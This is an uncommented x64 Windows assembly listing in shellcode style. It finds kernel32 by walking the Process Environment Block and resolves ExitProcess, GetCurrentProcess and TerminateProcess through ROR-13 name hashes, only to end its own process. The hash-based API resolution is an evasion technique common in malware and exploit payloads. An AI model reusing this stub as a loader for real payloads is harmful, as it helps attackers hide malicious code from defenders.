start:
    cld
    mov rbp, rsp
    sub rsp, 512
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]

    cmp byte ptr [rsi + 24], 0
    jne search_kernel32

    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32

    mov r12, rbx

    mov rcx, r12
    mov r8d, 0x73e2d87e
    call lookup_api
    mov r14, rax

    test r14, r14
    jnz do_exit_process

    mov rcx, r12
    mov r8d, 0x7b8f17e6
    call lookup_api
    mov r13, rax

    mov rcx, r12
    mov r8d, 0x78b5b983
    call lookup_api
    mov r14, rax

    test r13, r13
    jz done
    test r14, r14
    jz done

    sub rsp, 32
    call r13
    add rsp, 32

    mov rcx, rax
    xor edx, edx
    sub rsp, 32
    call r14
    add rsp, 32
    jmp done

do_exit_process:
    xor ecx, ecx
    sub rsp, 32
    call r14
    add rsp, 32

done:
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
